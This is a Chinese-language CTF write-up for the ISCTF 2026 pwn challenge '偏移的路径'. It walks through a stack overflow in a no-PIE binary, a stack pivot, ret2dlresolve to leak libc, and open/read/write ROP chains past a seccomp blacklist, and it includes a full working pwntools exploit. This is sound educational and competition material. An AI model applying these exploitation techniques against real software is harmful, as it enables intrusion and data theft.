# ISCTF 2026 — Pwn「偏移的路径」Writeup

## Flag

```
ISCTF{0d9c3397783b9b974930020df9e96c40}
```

远程 `nc 110.42.47.164 28219`，flag 在容器工作目录的相对路径 `flag` 下（不是 `/flag`）。

---

## 一、附件侦察

附件三个文件：

| 文件 | 大小 | 说明 |
|---|---|---|
| `pwn` | 16264 B | 主体，ELF64 静态偏移、无 PIE |
| `libc.so.6` | 2220400 B | Ubuntu GLIBC 2.35-0ubuntu3.15 |
| `ld-linux-x86-64.so.2` | 240936 B | 配套 loader |

```bash
$ checksec ./pwn
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
    SHSTK:    Enabled
    IBT:      Enabled
```

无 PIE 是最重要的信息：`.text`、`.plt`、`.bss` 的地址全部固定，可以直接硬编码。

```bash
$ objdump -T ./pwn | grep UND
0000000000000000      DF *UND*  0000000000000000  GLIBC_2.34  __libc_start_main
0000000000000000      DF *UND*  0000000000000000  GLIBC_2.2.5  setbuf
0000000000000000      DF *UND*  0000000000000000  GLIBC_2.2.5  read
0000000000000000      DF *UND*  0000000000000000  GLIBC_2.2.5  prctl
```

整个二进制只 import 了 4 个外部函数，**没有 printf、没有 puts、没有 write**。这一点决定了后面的所有走向：题目刻意不给任何输出手段，逼你自己造泄漏。

---

## 二、程序流程：三个函数，一个 read

`main` @ `0x401334`：

```asm
0x401334: endbr64
0x401338: push rbp
0x401339: mov  rbp, rsp
0x40133c: sub  rsp, 0x50
0x401340: call init                 ; setbuf(stdout/stdin/stderr, 0) ×3
0x401345: call init_sandbox         ; seccomp
0x40134a: test eax, eax
0x40134c: je   0x40135f
0x40134e: mov  eax, 1
0x401353: jmp  0x4013a6             ; leave; ret
0x40135f: call do
0x401364: <go>
```

`do` @ `0x401373` 是一段花指令式的跳转：

```asm
0x401373: pop  r15                  ; r15 = 返回地址 0x401364
0x401375: add  r15, 0x27            ; r15 = 0x40138b
0x401379: push r15
0x40137a: push rbp
0x40137b: mov  rbp, rsp
0x40137d: sub  rsp, 8
0x401381: leave
0x401382: ret                       ; → 0x40138b
```

`pop r15` 拿到 `call do` 的返回地址 `0x401364`，加 `0x27` 正好落在 `0x40138b` —— 也就是 `shellcode` 函数的入口。**`do` 的全部作用就是把控制流送进 `shellcode`。**

`shellcode` @ `0x40138b`：

```asm
0x40138b: lea  rax, [rbp-0x50]
0x40138f: mov  edx, 0xa0
0x401394: mov  rsi, rax
0x401397: mov  edi, 0
0x40139c: call read@plt             ; read(0, rbp-0x50, 0xa0)
0x4013a1: mov  eax, 0
0x4013a6: leave
0x4013a7: ret
```

整个题目只有这一个输入点：`read(0, rbp-0x50, 0xa0)`。缓冲区只有 0x50 字节，却读 0xa0 字节 —— **栈溢出 0x50 字节**，覆盖 saved rbp 与返回地址。

而 `shellcode` 这个名字本身就是提示：它读完就 `leave; ret`，`leave` 会执行 `mov rsp, rbp; pop rbp`，只要 saved rbp 可控，`rsp` 就完全可控 —— **这是现成的栈迁移原语（stack pivot）**。

---

## 三、沙箱：黑名单，不是白名单

`init_sandbox` @ `0x401178` 先 `prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0)`，再装 BPF：

```bash
$ seccomp-tools dump ./pwn
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000000  A = sys_number
 0001: 0x15 0x00 0x01 0x0000003b  if (A != execve) goto 0003
 0002: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0003: 0x15 0x00 0x01 0x00000142  if (A != execveat) goto 0005
 0004: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0005: 0x15 0x00 0x01 0x00000009  if (A != mmap) goto 0007
 0006: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0007: 0x15 0x00 0x01 0x000000c3  if (A != llistxattr) goto 0009
 0008: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0009: 0x15 0x00 0x01 0x0000000f  if (A != rt_sigreturn) goto 0011
 0010: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0011: 0x06 0x00 0x00 0x7fff0000  return ALLOW
```

这是**黑名单**：`execve` / `execveat` / `mmap` / `llistxattr` / `rt_sigreturn` 五个被 `ERRNO(1)` 拒绝，其余全部 `ALLOW`。

所以 `open` / `read` / `write` / `openat` 全都放行 —— 题目给的是标准 ORW 沙箱，不许 `execve`，不许 `mmap`（堵死"申请 RWX 内存跑 shellcode"）。

---

## 四、第二个死结：没有 `syscall`，没有 `pop rsi/rdx`

既然只能 ORW，就得自己拼 syscall。对整个 16 KB 的二进制做字节扫描：

```bash
$ python3 - <<'EOF'
d = open('pwn','rb').read()
for name, pat in [('syscall', b'\x0f\x05'), ('int80', b'\xcd\x80'),
                  ('sysenter', b'\x0f\x34'), ('pop rsi;ret', b'\x5e\xc3'),
                  ('pop rdx;ret', b'\x5a\xc3'), ('pop rax;ret', b'\x58\xc3')]:
    print(name, d.count(pat))
EOF
syscall 0
int80 0
sysenter 0
pop rsi;ret 0
pop rdx;ret 0
pop rax;ret 0
```

**全文件一个 `syscall` 指令都没有。** `ROPgadget --depth 20` 全量 154 条 gadget，只有两条能用：

```
0x40115d: pop rbp ; ret
0x401176: pop rdi ; ret
```

没有 `pop rsi`、没有 `pop rdx`、没有 `syscall`。栈是 NX（`GNU_STACK RW`），所以也不能 ret2shellcode。

这是题目的第二层设计：**二进制内部完全无法发起系统调用，必须把 libc 拉进来**。但二进制又没有 printf/puts/write，泄漏 libc 基址也无从谈起。

---

## 五、破局点：`ret2dlresolve`

`ret2dlresolve` 恰好绕开这两个死结：

1. 它只需要 `pop rdi` + `plt0` —— 而我们刚好有 `pop rdi; ret` @ `0x401176` 和 `.plt` @ `0x401020`；
2. 它可以让动态链接器把**任意 libc 符号**解析出来并调用，等于凭空给二进制加了一个 `puts`；
3. 它还能顺带泄漏 libc 基址（`puts` 打印某 GOT 表项的内容）。

这是唯一同时满足"无 syscall"和"无输出函数"的路。

### 5.1 主原语：可控 RBP 的循环 read

`shellcode` 的 `read(0, rbp-0x50, 0xa0)` 配合 `leave; ret`，是一个天然的"写 0xa0 字节 + 转向"原语：

- `buf` = `rbp-0x50`，读入 0xa0 字节，覆盖 `[rbp-0x50, rbp+0x50)`；
- `buf[0x48]` = `rbp-8`，**正好是 `call read` 压进去的返回地址 `0x4013a1`**；
- `buf[0x50:0x58]` = saved rbp → `leave` 的 `pop rbp`；
- `buf[0x58:0x60]` = 返回地址 → `leave` 后的 `ret`。

所以每块 payload 的结构是固定的：

```
[0x00 .. 0x48)   数据区（dlresolve 结构 / 字符串）
[0x48 .. 0x50)   必须填回 0x4013a1（read 的返回地址，被 payload 冲掉了）
[0x50 .. 0x58)   新的 rbp  → 填「下一块起始地址 + 0x50」
[0x58 .. 0xa0)   9 个 qword 的 ROP 链
```

**关键细节：`buf[0x50]` 必须写「下一块」的 rbp，不能写「本块」的。** 写成自己会导致 `read` 反复读回同一地址，链自锁 —— 现象是"发完一个 payload 就卡住/EOF"，而不会报任何错。这是本题最容易踩的坑。

### 5.2 `.bss` 选址：必须 ≥ 0x404800

RW 段是 `PT_LOAD 0x403e10/0x260`，页范围 `0x404000–0x405000`。

一开始把 `data_addr` 设为 `0x404100`，`plt0` 一调用就 SIGSEGV。原因是 `_dl_runtime_resolve` 会在栈上压好几个寄存器保存区，解析过程中栈向下增长；`0x404100` 距离页首太近，向上算 RBP 时会越界。

试到 `0x404800` 才稳定。最终布局：

```
S0 = 0x404800   dlresolve 结构 + 第一段链
S1 = 0x404900   dlresolve 结构（第二次）+ "flag" 字符串
S2 = 0x404a00   open / write 的链
S3 = 0x404b00   read 的链
BUFF = 0x404c00 flag 读出缓冲区
```

### 5.3 构造器

```python
S0,S1,S2,S3 = 0x404800, 0x404900, 0x404a00, 0x404b00
BUFF = 0x404c00
prdi = 0x401176   # pop rdi ; ret
prbp = 0x40115d   # pop rbp ; ret
plt0 = 0x401020   # .plt[0]
readg = 0x40138b  # shellcode(): read(0, rbp-0x50, 0xa0); leave; ret

def blk(nxt, data=b'', chain=()):
    b = bytearray(0xa0)
    b[0:len(data)] = data
    b[0x48:0x50] = p64(0x4013a1)      # 修复 call read 的返回地址
    b[0x50:0x58] = p64(nxt)           # 下一块的 rbp
    o = 0x58
    for g in chain:
        b[o:o+8] = p64(g); o += 8
    assert o <= 0xa0, "overflow %#x" % o
    return bytes(b)
```

`nxt` 传入的是「下一块起始地址 + 0x50」，因为 `leave` 之后 `rbp` 就是 `nxt`，而下一块的 `buf` = `nxt - 0x50`。

### 5.4 第一步：从栈落到 `.bss`

程序启动时 `rbp` 指向 main 的栈帧，`shellcode` 的 `read` 直接读在栈上。第一块 payload 的作用是把它自己搬到 `.bss`：

```python
io.send(blk(S0 + 0x50, b'', [readg]))
```

- `buf[0x50] = S0+0x50` → 新的 `rbp = S0+0x50`
- `buf[0x58] = readg` → `leave; ret` 之后跳到 `readg` 再来一轮
- 这一轮 `read` 的目标变成 `(S0+0x50) - 0x50 = S0`

于是后续所有块都落在 `.bss` 里，地址完全可控。

### 5.5 第二步：dlresolve 泄漏 libc

```python
dl = Ret2dlresolvePayload(elf, symbol='puts', args=[0x403ff0], data_addr=S0)
io.send(blk(S1 + 0x50, dl.payload,
            [prdi, 0x403ff0, plt0, dl.reloc_index, readg]))
```

`dl.resolve_addr = S0`、`dl.reloc_index = 0x279`、payload 长度 `0x50`。

调用序列是标准的 `ret2dlresolve` 三件套：

```
pop rdi ; ret
0x403ff0            ← puts 的参数 = .got.plt[0]，内容是 __libc_start_main
plt0                ← push link_map; jmp _dl_runtime_resolve
0x279               ← reloc_index
```

`_dl_runtime_resolve` 会按 `reloc_index` 在伪造的 `.rela.plt` / `.dynsym` / `.dynstr` 里找到符号名 `puts`，解析出真实地址并调用。

`puts` 打印 `0x403ff0` 处的 8 字节 —— 但 `puts` 遇到 `\x00` 就停，而 libc 地址高两字节是 `\x00\x00`，所以实际只会吐出 6 字节。

```python
leak = io.recv(timeout=3)
base = u64(leak[:6].ljust(8, b'\x00')) - libc.symbols['__libc_start_main']
assert (base & 0xfff) == 0
```

实测 `leak = b'\xc0\x9d\xc2g#{\n'` → `base = 0x7b2367c00000`，精确 4 KB 对齐，泄漏有效。

### 5.6 第三步：ORW

拿到 libc 基址后，附件 libc（2.35-0ubuntu3.15）的 gadget 全部可用：

```
pop rdi ; ret                    0x2a3e5
pop rsi ; ret                    0x2be51
pop rdx ; pop rbx ; ret          0x90469
pop rax ; pop rdx ; pop rbx ; ret 0x90468
ret                              0x29cd6
open   0x114630   read  0x114920   write 0x1149c0
```

三段链，每段 9 个 qword 以内：

```python
PRDI = base+0x2a3e5; PRSI = base+0x2be51; PRDX = base+0x90469
OPEN = base+libc.symbols['open']
READ = base+libc.symbols['read']
WRITE= base+libc.symbols['write']

# open("flag", 0)  —— 字符串放在 S1 的数据区
io.send(blk(S2+0x50, b'flag\x00', [PRDI,S1, PRSI,0, OPEN, readg]))

# read(3, BUFF, 0x100)
io.send(blk(S3+0x50, b'', [PRDX,0x100,0, PRDI,3, PRSI,BUFF, READ, readg]))

# write(1, BUFF, 0x100)
io.send(blk(S2+0x50, b'', [PRDI,1, PRSI,BUFF, PRDX,0x100,0, WRITE, readg]))
```

- `open` 的返回 fd 直接猜 `3`（进程只开了 0/1/2，`open` 必然拿 3），省掉一个 qword；
- `prdx` 是 `pop rdx; pop rbx; ret`，要占两个 qword（`0x100` 和一个丢弃值）；
- 每段链末尾都是 `readg`，读入下一个块继续执行。

---

## 六、完整 exp

```python
from pwn import *
context.arch = 'amd64'
context.log_level = 'error'

D = '/home/zerotwo/isctf_pwn/offset/'
elf  = ELF(D + 'pwn')
libc = ELF(D + 'libc.so.6')

prdi  = 0x401176
prbp  = 0x40115d
plt0  = 0x401020
readg = 0x40138b

S0, S1, S2, S3 = 0x404800, 0x404900, 0x404a00, 0x404b00
BUFF = 0x404c00

dl = Ret2dlresolvePayload(elf, symbol='puts', args=[0x403ff0], data_addr=S0)

def blk(nxt, data=b'', chain=()):
    b = bytearray(0xa0)
    b[0:len(data)] = data
    b[0x48:0x50] = p64(0x4013a1)
    b[0x50:0x58] = p64(nxt)
    o = 0x58
    for g in chain:
        b[o:o+8] = p64(g); o += 8
    assert o <= 0xa0
    return bytes(b)

# 本地要用附件 ld + libc 才能对上 2.35 的偏移
io = process([D+'ld-linux-x86-64.so.2', '--library-path', D, D+'pwn'], cwd=D)
# 远程：io = remote('110.42.47.164', 28219)

io.send(blk(S0+0x50, b'', [readg])); time.sleep(0.2)

io.send(blk(S1+0x50, dl.payload,
            [prdi, 0x403ff0, plt0, dl.reloc_index, readg]))
leak = io.recv(timeout=3)
base = u64(leak[:6].ljust(8, b'\x00')) - libc.symbols['__libc_start_main']
assert (base & 0xfff) == 0, hex(base)
print('libc', hex(base))

PRDI = base+0x2a3e5; PRSI = base+0x2be51; PRDX = base+0x90469
OPEN = base+libc.symbols['open']
READ = base+libc.symbols['read']
WRITE= base+libc.symbols['write']

io.send(blk(S2+0x50, b'flag\x00', [PRDI,S1, PRSI,0, OPEN, readg])); time.sleep(0.2)
io.send(blk(S3+0x50, b'', [PRDX,0x100,0, PRDI,3, PRSI,BUFF, READ, readg])); time.sleep(0.2)
io.send(blk(S2+0x50, b'', [PRDI,1, PRSI,BUFF, PRDX,0x100,0, WRITE, readg]))

out = b''
try:
    while True:
        c = io.recv(timeout=1.5)
        if not c: break
        out += c
except Exception:
    pass
print(out[:150])
```

本地验证（`echo 'ISCTF{l0c4l_0ffs3t_t3st}' > flag`）：

```
libc 0x7b2367c00000
OUT: b'ISCTF{l0c4l_0ffs3t_t3st}\n @\x00\x00...'
```

远程：

```
b'flag' ok  b'ISCTF{0d9c3397783b9b974930020df9e96c40}\x00\x00...'
```

---

## 七、踩坑记录

1. **`nxt` 写成本块地址 → 链自锁。** 表现是发完一个 payload 后进程卡住或 EOF，不报任何错。必须写「下一块起始 + 0x50」。
2. **`buf[0x48]` 必须修复。** `call read` 把 `0x4013a1` 压在 `rbp-8`，落在读入范围内。不填回去，`read` 一返回就跳到刚读进来的数据当代码执行。
3. **`.bss` 起始必须 ≥ 0x404800。** `0x404100`、`0x404400` 都会让 `_dl_runtime_resolve` 解析时栈越界 SIGSEGV。
4. **每块只有 9 个 qword 的链容量**（`0x58`–`0x98`）。ORW 三段各要 5–9 个 qword，必须分块。
5. **本地必须用附件 ld + libc。** `pwn` 的 interpreter 是系统 `/lib64/ld-linux-x86-64.so.2`，直接 `./pwn` 会加载宿主机的 glibc 2.39，附件 2.35 的所有偏移全错。正确姿势：
   ```python
   process([D+'ld-linux-x86-64.so.2', '--library-path', D, D+'pwn'], cwd=D)
   ```
6. **gdb 断点下不上。** 用 `ld-linux` 显式启动时，`0x40138b` 这类地址在断点安装时还没映射，报 `Cannot access memory at address`。要么 `starti` 之后再下断，要么在 pwntools 里 attach。
7. **`puts` 泄漏只有 6 字节。** 高两字节是 `\x00\x00`，`puts` 遇零截断。要 `ljust(8, b'\x00')` 再 `u64`。
8. **`ROPgadget` 在 libc 上的偏移要复核。** 早前以为 `0x2a3e5` / `0x2be51` 偏了 1，实际是从函数头反汇编造成的误读，ROPgadget 报的偏移是对的。

---

## 八、要点

- 只有 4 个 import、没有输出函数，是"必须自己造泄漏"的信号 —— `ret2dlresolve` 是标准答案。
- 全文件 0 个 `syscall`、0 个 `pop rsi/rdx`，说明作者不想让你在二进制内部拼 ORW，必须借 libc。
- `read(0, rbp-0x50, 0xa0)` + `leave; ret` 是一个完整的"任意地址写 0xa0 字节 + 链式转向"原语，`rbp` 的取值就是下一块的地址，这是整条链的骨架。
- 黑名单 seccomp（只禁 `execve`/`mmap`）比白名单更好打 —— 但要记住 `mmap` 被禁意味着不能靠 RWX 内存跑 shellcode，只能纯 ROP。
- 栈迁移类题目，`.bss` 的选址往往比链本身更难：ld.so 解析器、`printf` 系列函数都会在栈/堆上做额外的读写下压，留足余量（本题 0x800）。